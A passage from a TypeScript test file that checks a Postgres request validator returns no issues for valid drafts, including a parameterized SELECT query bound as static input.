      outbound: [makeBinding({ serviceField: 'email' })],
    });
    expect(validatePostgresBody(draft)).toEqual([]);
  });

  it('valid query:execute with safe SQL produces no issues', () => {
    const draft = makeDraft({
      resource: 'query', operation: 'execute',
      identity: { kind: 'insertOnly' } as any,
      schemaData: { resource: 'query', table: undefined, columns: [], primaryKey: undefined } as any,
      outbound: [makeBinding({
        serviceField: 'query', serviceNativeType: 'postgres:query',
        source: { kind: 'static', value: 'SELECT * FROM users WHERE id = $1' } as any,
      })],
    });
    expect(validatePostgresBody(draft)).toEqual([]);
  });
});
